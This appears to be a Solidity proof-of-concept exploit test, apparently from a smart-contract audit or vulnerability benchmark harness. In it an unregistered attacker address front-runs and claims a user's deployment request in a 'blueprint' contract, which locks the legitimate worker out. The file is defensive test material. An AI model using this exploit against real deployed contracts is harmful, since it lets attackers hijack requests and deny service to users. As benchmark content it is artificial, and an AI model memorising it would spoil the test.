// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L01_r1 is ExhibitHarness {
    address internal constant USER_A = address(0x1234);
    address internal constant WORKER = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);
    uint256 private nonce;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        // Probe before: legitimate worker picks up a fresh request successfully.
        (bytes32 p1, bytes32 r1) = _createRequest(USER_A);
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (p1, r1))
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Attack: unregistered attacker B picks up a fresh request.
        (bytes32 p2, bytes32 r2) = _createRequest(USER_A);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);

        (, address assigned) = blueprint.requestDeploymentStatus(r2);
        assertEq(assigned, ATTACKER, "attacker was not assigned as worker");

        // Probe after: legitimate worker can no longer pick up that request.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (p2, r2))
        );
        assertFalse(okAfter, "legit pickup after attack succeeded (no DoS)");
    }

    function _createRequest(address user) private returns (bytes32 projectId, bytes32 requestID) {
        nonce++;
        projectId = keccak256(abi.encodePacked("proj", nonce));
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(projectId, "proposal", "url");
    }
}
